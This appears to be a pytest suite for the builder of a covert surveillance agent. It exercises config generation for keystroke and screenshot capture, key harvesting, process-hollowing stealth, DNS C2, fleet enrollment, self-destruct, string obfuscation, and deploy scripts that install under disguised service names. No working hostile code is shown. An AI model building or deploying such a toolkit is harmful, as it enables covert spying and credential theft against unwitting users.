"""Tests for the payload builder package."""

from __future__ import annotations

import base64
import hashlib
from pathlib import Path
from unittest import mock

import pytest
import yaml

from build import config_builder
from build.embed import embedded_config_path, write_embedded_config
from build.pipeline import build_payload
from build.scripts import (
    generate_deploy_cmd,
    generate_deploy_script,
    generate_stub_script,
)
from build.string_encryptor import encrypt_strings
from config.settings import Settings
from storage.fleet_storage import FleetStorage

FORM = {
    "name": "test-payload",
    "campaign": "alpha",
    "target_os": "linux",
    "payload_id": "abc123",
    "listener_url": "http://localhost:8000/ingest",
    "server_public_key": base64.b64encode(b"k" * 32).decode(),
    "transport_method": "http",
    "controller_url": "http://localhost:8080/api/v1/fleet",
    "enrollment_key": "enroll-key",
    "report_interval": 15,
    "captures": {"keyboard": {"enabled": True}, "screenshot": {"enabled": True}},
    "stealth": {"level": "high", "hollowing": True, "etw": False},
    "harvest": {"enabled": True, "sources": ["keys"]},
    "fleet": {"enabled": True, "auth": {"allow_default_secret": True}},
    "self_destruct": {"secure_wipe": True},
    "c2": {"enabled": True, "method": "dns", "domain": "c2.example.com"},
}


class TestConfigBuilder:
    def test_merge_form_overrides(self):
        cfg = config_builder.build_config(FORM)
        assert cfg["payload_id"] == "abc123"
        assert cfg["general"]["report_interval"] == 15
        assert cfg["transport"]["http"]["url"] == "http://localhost:8000/ingest"
        assert cfg["encryption"]["e2e"]["server_public_key"] == FORM["server_public_key"]
        assert cfg["capture"]["keyboard"]["enabled"] is True
        assert cfg["stealth"]["level"] == "high"
        assert cfg["stealth"]["enabled"] is True
        assert cfg["stealth"]["hollowing"]["enabled"] is True
        assert cfg["harvest"]["enabled"] is True
        assert cfg["fleet"]["agent"]["controller_url"].endswith("/api/v1/fleet")
        assert cfg["fleet"]["agent"]["enrollment_key"] == "enroll-key"
        assert cfg["self_destruct"]["secure_wipe"] is True
        assert cfg["c2"]["dns"]["domain"] == "c2.example.com"

    def test_generates_payload_id_when_missing(self):
        form = dict(FORM)
        form.pop("payload_id")
        cfg = config_builder.build_config(form)
        assert cfg["payload_id"]
        assert len(cfg["payload_id"]) == 32

    def test_validation_invalid_target(self):
        form = {**FORM, "target_os": "plan9"}
        with pytest.raises(ValueError, match="target_os"):
            config_builder.build_config(form)

    def test_validation_requires_listener_url(self):
        form = {**FORM, "listener_url": ""}
        with pytest.raises(ValueError, match="listener_url"):
            config_builder.build_config(form)

    def test_validation_requires_public_key(self):
        form = {**FORM, "server_public_key": ""}
        with pytest.raises(ValueError, match="server_public_key"):
            config_builder.build_config(form)

    def test_yaml_round_trip_and_settings_load(self, tmp_path: Path):
        cfg = config_builder.build_config(FORM)
        yaml_text = config_builder.to_yaml(cfg)
        parsed = yaml.safe_load(yaml_text)
        assert parsed["payload_id"] == "abc123"
        assert (
            config_builder.config_hash(yaml_text) == hashlib.sha256(yaml_text.encode()).hexdigest()
        )
        path = tmp_path / "payload.yaml"
        path.write_text(yaml_text)
        Settings.reset()
        settings = Settings(str(path))
        assert settings.get("payload_id") == "abc123"
        assert settings.get("general.report_interval") == 15


class TestScripts:
    def test_deploy_sh_embeds_values(self):
        cfg = config_builder.build_config(FORM)
        name, script = generate_deploy_script(
            "linux",
            cfg,
            payload_id="abc123",
            listener_url=FORM["listener_url"],
            fleet_url=FORM["controller_url"],
            enrollment_key="enroll-key",
        )
        assert name == "deploy.sh"
        assert "LISTENER_URL=" in script
        assert 'ENROLLMENT_KEY="enroll-key"' in script
        assert "system-helper" in script
        assert "$CONFIG_DIR/config.yaml" in script
        encoded = script.split('echo "')[1].split('"')[0]
        decoded_config = base64.b64decode(encoded).decode()
        assert "payload_id: abc123" in decoded_config

    def test_deploy_ps1_and_cmd(self):
        cfg = config_builder.build_config(FORM)
        name, script = generate_deploy_script("windows", cfg)
        assert name == "deploy.ps1"
        assert "FromBase64String" in script
        cmd_name, cmd = generate_deploy_cmd()
        assert cmd_name == "deploy.cmd"
        assert "deploy.ps1" in cmd

    def test_stub_script(self):
        name, script = generate_stub_script("linux", "http://localhost:8000", "abc123")
        assert name == "stub.py"
        assert "/payload/" in script
        assert "abc123" in script
        assert "CONFIG_PATH" in script


class TestEmbedAndEncrypt:
    def test_write_embedded_config(self, tmp_path: Path):
        target = write_embedded_config(tmp_path, "payload_id: abc\n")
        assert target.exists()
        assert target.read_text() == "payload_id: abc\n"
        assert embedded_config_path(tmp_path) == target

    def test_string_encryptor_rewrites_source(self, tmp_path: Path):
        pkg = tmp_path / "sample"
        pkg.mkdir()
        (pkg / "__init__.py").write_text("")
        (pkg / "mod.py").write_text(
            '"""A docstring mentioning https://example.com and keylogger."""\n'
            "from __future__ import annotations\n"
            'URL = "https://example.com/api"\n'
            'SAFE = "hello"\n'
        )
        stats = encrypt_strings(tmp_path)
        assert stats["files_changed"] == 1
        assert stats["strings_encrypted"] >= 1
        rewritten = (pkg / "mod.py").read_text()
        assert "_sdec(" in rewritten
        assert "https://example.com/api" not in rewritten
        assert "keylogger" in rewritten  # docstring preserved
        assert (tmp_path / "config" / "_strkey.py").exists()


class TestNuitkaPipeline:
    def test_build_without_nuitka_errors(self, tmp_path: Path):
        cfg_path = tmp_path / "config.yaml"
        cfg_path.write_text(config_builder.to_yaml(config_builder.build_config(FORM)))
        with mock.patch("importlib.util.find_spec", return_value=None):
            result = build_payload(str(cfg_path), "linux", "standard", str(tmp_path / "out"))
        assert result["error"] == "nuitka not installed"

    def test_build_mocked_nuitka(self, tmp_path: Path):
        cfg_path = tmp_path / "config.yaml"
        cfg_path.write_text(config_builder.to_yaml(config_builder.build_config(FORM)))
        out_dir = tmp_path / "out"

        def fake_run(cmd, **kwargs):
            out_dir.mkdir(parents=True, exist_ok=True)
            artifact = out_dir / "system_service"
            artifact.write_bytes(b"binary-data")
            result = mock.Mock()
            result.returncode = 0
            result.stdout = ""
            result.stderr = ""
            return result

        with (
            mock.patch("importlib.util.find_spec", return_value=object()),
            mock.patch("build.pipeline.subprocess.run", side_effect=fake_run),
            mock.patch("build.pipeline.shutil.which", return_value=None),
        ):
            result = build_payload(str(cfg_path), "linux", "hardened", str(out_dir))
        assert result["kind"] == "binary"
        assert result["size"] == len(b"binary-data")
        assert Path(result["artifact_path"]).exists()


class TestPayloadAPI:
    @pytest.fixture
    def client(self, tmp_path: Path):
        Settings.reset()
        settings = Settings()
        settings.set("payload.data_dir", str(tmp_path / "payloads"))
        settings.set("general.data_dir", str(tmp_path / "data"))
        settings.set("storage.sqlite_path", str(tmp_path / "captures.db"))
        settings.set("fleet.database_path", str(tmp_path / "fleet.db"))

        from fastapi.testclient import TestClient

        from dashboard.app import create_app
        from dashboard.routes.fleet_dashboard_api import get_current_user_api

        app = create_app()
        app.dependency_overrides[get_current_user_api] = lambda: "admin"
        with TestClient(app) as test_client:
            yield test_client
        Settings.reset()

    def test_preview_build_download_delete(self, client):
        res = client.get("/api/dashboard/payloads/templates")
        assert res.status_code == 200
        names = {t["name"] for t in res.json()["templates"]}
        assert {"stealth", "full_capture", "harvest_only"} <= names

        res = client.get("/api/dashboard/payloads/defaults")
        assert res.status_code == 200
        assert "listener_url" in res.json()

        res = client.post("/api/dashboard/payloads/preview", json={"form": FORM})
        assert res.status_code == 200
        preview = res.json()
        assert "payload_id: abc123" in preview["config_yaml"]
        assert preview["config_hash"]

        res = client.post(
            "/api/dashboard/payloads/preview",
            json={"form": {**FORM, "target_os": "plan9"}},
        )
        assert res.status_code == 400

        res = client.post(
            "/api/dashboard/payloads/build",
            json={"form": FORM, "artifacts": ["config", "script", "stub"]},
        )
        assert res.status_code == 200
        job_id = res.json()["job_id"]
        job = client.get(f"/api/dashboard/payloads/jobs/{job_id}").json()
        assert job["status"] == "done"
        assert job["progress"] == 100
        kinds = {a["kind"] for a in job["result"]["artifacts"]}
        assert kinds == {"config", "script", "stub"}

        listed = client.get("/api/dashboard/payloads").json()
        assert listed["total"] == 1

        res = client.get("/api/dashboard/payloads/abc123/download/config")
        assert res.status_code == 200
        assert "payload_id: abc123" in res.text
        res = client.get("/api/dashboard/payloads/abc123/download/script")
        assert res.status_code == 200
        assert "LISTENER_URL=" in res.text

        res = client.delete("/api/dashboard/payloads/abc123")
        assert res.status_code == 200
        assert client.get("/api/dashboard/payloads").json()["total"] == 0

    def test_binary_failure_keeps_sync_artifacts(self, client, monkeypatch):
        import time

        monkeypatch.setattr(
            "dashboard.routes.payload_api.run_build_pipeline",
            lambda *args, **kwargs: {"error": "nuitka not installed"},
        )
        res = client.post(
            "/api/dashboard/payloads/build",
            json={
                "form": FORM,
                "artifacts": ["config", "script", "binary"],
            },
        )
        assert res.status_code == 200
        job_id = res.json()["job_id"]
        job = {}
        deadline = time.time() + 5
        while time.time() < deadline:
            job = client.get(f"/api/dashboard/payloads/jobs/{job_id}").json()
            if job["status"] in ("done", "error"):
                break
            time.sleep(0.02)
        assert job["status"] == "error"
        assert "nuitka not installed" in job["error"]
        kinds = {a["kind"] for a in job["result"]["artifacts"]}
        assert {"config", "script"} <= kinds
        assert client.get("/api/dashboard/payloads/abc123/download/config").status_code == 200


class TestPayloadManifest:
    def test_payload_crud_and_enrollment_keys(self, tmp_path: Path):
        storage = FleetStorage(str(tmp_path / "fleet.db"))
        try:
            payload_id = storage.create_payload(
                {
                    "name": "p1",
                    "campaign": "c1",
                    "tags": ["a"],
                    "target_os": "linux",
                    "config_yaml": "payload_id: x\n",
                    "config_hash": "hash",
                    "payload_id": "px",
                    "artifacts": [{"kind": "config", "path": "/tmp/c"}],
                }
            )
            fetched = storage.get_payload(payload_id)
            assert fetched is not None
            assert fetched["name"] == "p1"
            assert fetched["tags"] == ["a"]
            assert fetched["artifacts"][0]["kind"] == "config"
            assert storage.get_payload("px")["id"] == payload_id
            assert len(storage.list_payloads()) == 1
            assert storage.update_payload_artifacts(payload_id, [])
            assert storage.get_payload(payload_id)["artifacts"] == []
            assert storage.delete_payload(payload_id) is not None
            assert storage.get_payload(payload_id) is None

            record = storage.create_enrollment_key(label="team")
            assert storage.validate_enrollment_key(record["key"]) is True
            assert len(storage.list_enrollment_keys()) == 1
            assert storage.revoke_enrollment_key(record["key"]) is True
            assert storage.validate_enrollment_key(record["key"]) is False
        finally:
            storage.close()
